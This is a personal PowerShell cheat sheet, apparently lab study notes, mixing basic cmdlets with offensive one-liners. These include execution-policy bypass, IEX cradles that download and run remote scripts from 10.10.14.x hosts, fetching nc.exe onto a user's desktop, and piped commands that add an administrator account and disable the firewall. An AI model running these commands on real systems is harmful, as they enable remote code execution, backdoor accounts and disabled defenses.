## Goals
* To learn Powershell

## Ref
* https://www.guru99.com/powershell-tutorial.html
* https://www.tutorialspoint.com/powershell/index.htm

## Directory
* Win2012: (64 bit) **`C:\Windows\SysNative\WindowsPowershell\v1.0\powershell.exe`**

## ExecutionPolicy
* Allow to run remote signed: `set-ExecutionPolicy RemoteSigned`
* **Bypass and run PS: `CMD > powershell -nologo -executionpolicy bypass -file test.ps1`**
![image](https://user-images.githubusercontent.com/55306768/74001086-d0800c80-499c-11ea-9211-83c21155d7bb.png)

## Run using powershell 64 bit
* `%SystemRoot%\sysnative\WindowsPowerShell\v1.0\powershell.exe`
* **`%SystemRoot%\sysnative\WindowsPowerShell\v1.0\powershell.exe "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.10/39719.ps1')"`**

## Download file
* https://github.com/lethanhtung01011980/Notes/wiki/File-transfer-PowerShell
* **`powershell.exe (New-Object System.Net.WebClient).DownloadFile('http://10.10.14.9/nc.exe', 'C:\Users\kostas\Desktop\nc.exe')`**
* (Not working?) In PS Shell, PS > `IEX(New-Object Net.Webclient).downloadString('http://10.10.14.4/Sherlock.ps1')`

## Run
* `.\FirstScript.ps1`
* `& "X:\FirstScript.ps1"`
* 'cmd > powershell.exe > .\FirstScript.ps1'
* In cmd, **`powershell.exe .\hello.ps1`**

## Run CMD in PowerShell
* PS > "dir" | cmd
* `"net user newuser2 Password123 /add" | cmd`
* `"net localgroup administrators newuser2 /add" | cmd`
* `"netsh advfirewall set allprofiles state off" | cmd`

## Editor
![image](https://user-images.githubusercontent.com/55306768/74001227-5b610700-499d-11ea-8405-de36992705d3.png)

## Common commands
Ref: https://www.guru99.com/powershell-tutorial.html
* Create folder: `New-Item -Path 'X:\Guru99' -ItemType Directory`
* Echo: `Write-Host "Hello, Kevin"`
* Create file: `New-Item "D:\hello2.ps1" -ItemType File`
* Write to file: `Set-Content "D:\hello2.ps1" 'Welcome to TutorialsPoint'`
* Read from file: `Get-Content "D:\hello2.ps1"`
* Get current location: `Get-Location`

Invoke a command
* $Command = 'Get-Process'
* Invoke-Expression $Command 
* IEX $Command

## Tutorial
* Tutorial: https://www.tutorialspoint.com/powershell/index.htm
* Special variables: https://www.tutorialspoint.com/powershell/powershell_special_variables.htm
* String: `@"This is a string"@`
